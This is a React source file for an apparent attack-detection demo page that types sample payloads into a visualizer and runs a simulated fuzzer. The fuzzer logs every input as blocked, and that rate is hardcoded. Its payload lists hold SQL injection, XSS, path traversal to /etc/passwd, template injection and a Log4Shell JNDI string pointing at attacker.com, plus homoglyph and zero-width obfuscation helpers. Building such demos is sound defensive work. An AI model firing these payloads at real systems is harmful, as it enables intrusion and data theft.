import React, { useState, useEffect, useRef } from 'react';
import { Terminal, RefreshCw, Bug, Zap, Play, Square, Activity, Volume2, VolumeX } from 'lucide-react';
import AutomataVisualizer from '../components/analysis/AutomataVisualizer';
import { useTranslation } from 'react-i18next';
import { sonification } from '../utils/sonification';

const AttackPlayground: React.FC = () => {
    const { t } = useTranslation();
    const [input, setInput] = useState('');
    const [activeScenario, setActiveScenario] = useState<string | null>(null);

    // Auto-Attacker State
    const [isAutoAttacking, setIsAutoAttacking] = useState(false);
    const [attackStats, setAttackStats] = useState({ total: 0, blocked: 0, speed: 0 });
    const [attackLogs, setAttackLogs] = useState<string[]>([]);
    const [isMuted, setIsMuted] = useState(false);
    const attackIntervalRef = useRef<number | null>(null);
    const startTimeRef = useRef<number>(0);

    const scenarios = [
        {
            id: 'sqli',
            name: t('playground.sqli_name'),
            description: t('playground.sqli_desc'),
            payload: "' OR '1'='1",
            difficulty: 'Medium'
        },
        {
            id: 'xss',
            name: t('playground.xss_name'),
            description: t('playground.xss_desc'),
            payload: "<script>alert('pwned')</script>",
            difficulty: 'Hard'
        },
        {
            id: 'obfuscation',
            name: t('playground.obfuscation_name'),
            description: t('playground.obfuscation_desc'),
            payload: "http://%77%77%77%2e%67%6f%6f%67%6c%65%2e%63%6f%6d",
            difficulty: 'Expert'
        }
    ];

    const fuzzingPayloads = [
        "' OR 1=1 --",
        "<script>alert(1)</script>",
        "admin' --",
        "javascript:void(0)",
        "UNION SELECT * FROM users",
        "../../etc/passwd",
        "%00",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        "{{7*7}}",
        "${jndi:ldap://attacker.com/a}"
    ];

    useEffect(() => {
        sonification.setMute(isMuted);
    }, [isMuted]);

    const runScenario = (payload: string, id: string) => {
        if (isAutoAttacking) return;
        setActiveScenario(id);
        setInput('');
        let i = 0;
        const interval = setInterval(() => {
            setInput(payload.substring(0, i + 1));
            sonification.playSafeTone(); // Play tone on type
            i++;
            if (i === payload.length) clearInterval(interval);
        }, 100);
    };

    const toggleAutoAttack = () => {
        if (isAutoAttacking) {
            // Stop Attack
            setIsAutoAttacking(false);
            if (attackIntervalRef.current) clearInterval(attackIntervalRef.current);
        } else {
            // Start Attack
            setIsAutoAttacking(true);
            setAttackStats({ total: 0, blocked: 0, speed: 0 });
            setAttackLogs([]);
            startTimeRef.current = Date.now();

            attackIntervalRef.current = setInterval(() => {
                const randomPayload = fuzzingPayloads[Math.floor(Math.random() * fuzzingPayloads.length)];
                // Mutate payload slightly to ensure uniqueness
                const mutatedPayload = randomPayload + `_id:${Math.floor(Math.random() * 1000)}`;

                setInput(mutatedPayload);
                sonification.playAttackSound();

                setAttackStats(prev => {
                    const elapsed = (Date.now() - startTimeRef.current) / 1000;
                    const newTotal = prev.total + 1;
                    return {
                        total: newTotal,
                        blocked: newTotal, // Assuming 100% block rate for demo
                        speed: Math.round(newTotal / (elapsed || 1))
                    };
                });

                setAttackLogs(prev => {
                    const newLog = `[BLOCKED] ${mutatedPayload.substring(0, 20)}...`;
                    return [newLog, ...prev].slice(0, 8);
                });
            }, 50); // 20 attacks per second (simulated high speed)
        }
    };

    const applyHomoglyph = () => {
        const mutations: Record<string, string> = { 'a': 'а', 'e': 'е', 'o': 'о', 'p': 'р', 'c': 'с' };
        const newText = input.split('').map(char => mutations[char] || char).join('');
        setInput(newText);
        sonification.playRiskTone(0.8);
    };

    const applyZeroWidth = () => {
        const zwsp = '\u200B';
        const newText = input.split('').join(zwsp);
        setInput(newText);
        sonification.playRiskTone(0.9);
    };

    const applyBase64 = () => {
        try {
            setInput(btoa(input));
            sonification.playRiskTone(0.7);
        } catch (e) {
            // Ignore invalid chars
        }
    };

    return (
        <div className="max-w-7xl mx-auto px-4 py-8">
            <div className="mb-8 flex justify-between items-end">
                <div>
                    <div className="flex items-center space-x-3 mb-2">
                        <div className="p-2 bg-pink-500/10 rounded-lg text-pink-400">
                            <Bug className="w-6 h-6" />
                        </div>
                        <h1 className="text-3xl font-bold text-white">{t('playground.title')}</h1>
                    </div>
                    <p className="text-slate-400">{t('playground.subtitle')}</p>
                </div>
                <button
                    onClick={() => setIsMuted(!isMuted)}
                    className={`flex items-center px-3 py-2 rounded-lg border transition-colors ${isMuted
                        ? 'bg-slate-800 text-slate-500 border-slate-700'
                        : 'bg-neon-teal/10 text-neon-teal border-neon-teal/30'}`}
                >
                    {isMuted ? <VolumeX className="w-4 h-4 mr-2" /> : <Volume2 className="w-4 h-4 mr-2" />}
                    {isMuted ? t('sonification.disable') : t('sonification.enable')}
                </button>
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-3 gap-8">
                {/* Control Panel */}
                <div className="space-y-6">
                    {/* Auto-Attacker Panel */}
                    <div className={`border rounded-xl p-6 transition-all duration-300 ${isAutoAttacking ? 'bg-red-900/10 border-red-500/50 shadow-[0_0_30px_rgba(239,68,68,0.1)]' : 'bg-slate-900 border-slate-800'}`}>
                        <h3 className="text-lg font-bold text-white mb-4 flex items-center">
                            <Activity className={`w-5 h-5 mr-2 ${isAutoAttacking ? 'text-red-500 animate-pulse' : 'text-slate-400'}`} />
                            {t('auto_attacker.title')}
                        </h3>

                        <div className="grid grid-cols-2 gap-4 mb-6">
                            <div className="bg-black/30 p-3 rounded-lg border border-white/5">
                                <div className="text-xs text-slate-500 mb-1">{t('auto_attacker.stats_total')}</div>
                                <div className="text-2xl font-mono font-bold text-white">{attackStats.total}</div>
                            </div>
                            <div className="bg-slate-950/50 rounded-lg p-3 border border-slate-800">
                                <div className="text-slate-500 text-xs mb-1">{t('auto_attacker.stats_blocked')}</div>
                                <div className="text-2xl font-mono font-bold text-neon-teal">{attackStats.blocked}</div>
                            </div>
                        </div>

                        {/* Attack Logs */}
                        <div className="mt-4 bg-black/40 rounded-lg p-3 h-32 overflow-hidden font-mono text-xs border border-slate-800/50 mb-4">
                            <div className="text-slate-500 mb-2 uppercase tracking-wider text-[10px]">Live Attack Log</div>
                            <div className="space-y-1">
                                {attackLogs.map((log, i) => (
                                    <div key={i} className="text-red-400/80 animate-in fade-in slide-in-from-left-2 duration-200">
                                        <span className="text-slate-600 mr-2">[{new Date().toLocaleTimeString().split(' ')[0]}]</span>
                                        {log}
                                    </div>
                                ))}
                                {attackLogs.length === 0 && <div className="text-slate-700 italic">Waiting for attack stream...</div>}
                            </div>
                        </div>

                        <button
                            onClick={toggleAutoAttack}
                            className={`w-full py-3 rounded-lg font-bold flex items-center justify-center transition-all ${isAutoAttacking
                                ? 'bg-red-500 hover:bg-red-600 text-white shadow-lg shadow-red-500/20'
                                : 'bg-slate-800 hover:bg-slate-700 text-slate-300 border border-slate-700'
                                }`}
                        >
                            {isAutoAttacking ? (
                                <><Square className="w-4 h-4 mr-2 fill-current" /> {t('auto_attacker.stop')}</>
                            ) : (
                                <><Play className="w-4 h-4 mr-2 fill-current" /> {t('auto_attacker.start')}</>
                            )}
                        </button>

                        {isAutoAttacking && (
                            <div className="mt-4 text-xs font-mono text-red-400 text-center animate-pulse">
                                {t('auto_attacker.mode_fuzzing')}
                            </div>
                        )}
                    </div>

                    <div className="bg-slate-900 border border-slate-800 rounded-xl p-6">
                        <h3 className="text-lg font-bold text-white mb-4 flex items-center">
                            <Terminal className="w-4 h-4 mr-2 text-neon-teal" />
                            {t('playground.scenarios_title')}
                        </h3>
                        <div className="space-y-3">
                            {scenarios.map((scenario) => (
                                <button
                                    key={scenario.id}
                                    onClick={() => runScenario(scenario.payload, scenario.id)}
                                    disabled={isAutoAttacking}
                                    className={`w-full text-left p-4 rounded-lg border transition-all ${activeScenario === scenario.id
                                        ? 'bg-pink-500/10 border-pink-500/50 text-white'
                                        : 'bg-slate-800/50 border-slate-700 text-slate-400 hover:bg-slate-800 hover:border-slate-600'
                                        } ${isAutoAttacking ? 'opacity-50 cursor-not-allowed' : ''}`}
                                >
                                    <div className="flex justify-between items-start mb-1">
                                        <span className="font-bold">{scenario.name}</span>
                                        <span className="text-xs px-2 py-0.5 rounded bg-slate-950 text-slate-500 border border-slate-800">
                                            {scenario.difficulty}
                                        </span>
                                    </div>
                                    <p className="text-xs opacity-70 mb-2">{scenario.description}</p>
                                    <code className="text-xs bg-black/30 px-2 py-1 rounded font-mono text-pink-400 block truncate">
                                        {scenario.payload}
                                    </code>
                                </button>
                            ))}
                        </div>
                    </div>

                    {/* Mutation Lab Controls */}
                    <div className="bg-slate-900/50 border border-slate-800 rounded-xl p-4">
                        <h3 className="text-sm font-mono font-bold text-slate-400 uppercase mb-3 flex items-center">
                            <Zap className="w-4 h-4 mr-2 text-yellow-500" />
                            {t('forensics.mutation_lab')}
                        </h3>
                        <div className="flex flex-wrap gap-2">
                            <button
                                onClick={applyHomoglyph}
                                disabled={isAutoAttacking}
                                className="px-3 py-1.5 bg-slate-800 hover:bg-slate-700 text-slate-300 text-xs rounded border border-slate-700 transition-colors disabled:opacity-50"
                            >
                                {t('forensics.apply_homoglyph')}
                            </button>
                            <button
                                onClick={applyZeroWidth}
                                disabled={isAutoAttacking}
                                className="px-3 py-1.5 bg-slate-800 hover:bg-slate-700 text-slate-300 text-xs rounded border border-slate-700 transition-colors disabled:opacity-50"
                            >
                                {t('forensics.apply_zerowidth')}
                            </button>
                            <button
                                onClick={applyBase64}
                                disabled={isAutoAttacking}
                                className="px-3 py-1.5 bg-slate-800 hover:bg-slate-700 text-slate-300 text-xs rounded border border-slate-700 transition-colors disabled:opacity-50"
                            >
                                {t('forensics.apply_base64')}
                            </button>
                            <button
                                onClick={() => setInput('')}
                                disabled={isAutoAttacking}
                                className="px-3 py-1.5 bg-red-900/20 hover:bg-red-900/30 text-red-400 text-xs rounded border border-red-900/30 transition-colors ml-auto disabled:opacity-50"
                            >
                                {t('forensics.reset')}
                            </button>
                        </div>
                    </div>

                    <div className="bg-slate-900 border border-slate-800 rounded-xl p-6">
                        <h3 className="text-lg font-bold text-white mb-4">{t('playground.manual_override')}</h3>
                        <textarea
                            value={input}
                            onChange={(e) => {
                                setInput(e.target.value);
                                sonification.playSafeTone();
                            }}
                            disabled={isAutoAttacking}
                            className="w-full h-32 bg-slate-950 border border-slate-800 rounded-lg p-3 text-slate-300 font-mono text-sm focus:outline-none focus:border-neon-teal/50 transition-colors resize-none disabled:opacity-50"
                            placeholder={t('playground.placeholder')}
                        />
                        <div className="flex justify-end mt-2">
                            <button
                                onClick={() => setInput('')}
                                disabled={isAutoAttacking}
                                className="text-xs text-slate-500 hover:text-white flex items-center disabled:opacity-50"
                            >
                                <RefreshCw className="w-3 h-3 mr-1" /> {t('common.clear')}
                            </button>
                        </div>
                    </div>
                </div>

                {/* Visualization Area */}
                <div className="lg:col-span-2">
                    <div className="bg-slate-900 border border-slate-800 rounded-xl p-1 overflow-hidden h-[600px] relative">
                        <div className="absolute top-4 left-4 z-10 bg-slate-950/80 backdrop-blur px-3 py-1 rounded-full border border-slate-800 text-xs text-slate-400 flex items-center">
                            {isAutoAttacking ? (
                                <span className="flex items-center text-red-400 font-bold">
                                    <Activity className="w-3 h-3 mr-2 animate-pulse" />
                                    {t('auto_attacker.status_active')}
                                </span>
                            ) : (
                                t('playground.realtime_monitor')
                            )}
                        </div>
                        <AutomataVisualizer input={input} isAnalyzing={isAutoAttacking} />

                        {/* Status Overlay */}
                        <div className="absolute bottom-4 left-4 right-4 bg-slate-950/90 backdrop-blur border border-slate-800 p-4 rounded-lg flex justify-between items-center">
                            <div className="flex items-center space-x-3">
                                <div className={`w-2 h-2 rounded-full ${input.length > 0 ? 'bg-green-500 animate-pulse' : 'bg-slate-600'}`} />
                                <span className="text-sm font-mono text-slate-300">
                                    {input.length > 0 ? t('playground.processing') : t('playground.idle')}
                                </span>
                            </div>
                            <div className="text-xs font-mono text-slate-500">
                                {t('playground.len')}: {input.length} | {t('playground.state')}: q{input.length % 4}
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    );
};

export default AttackPlayground;
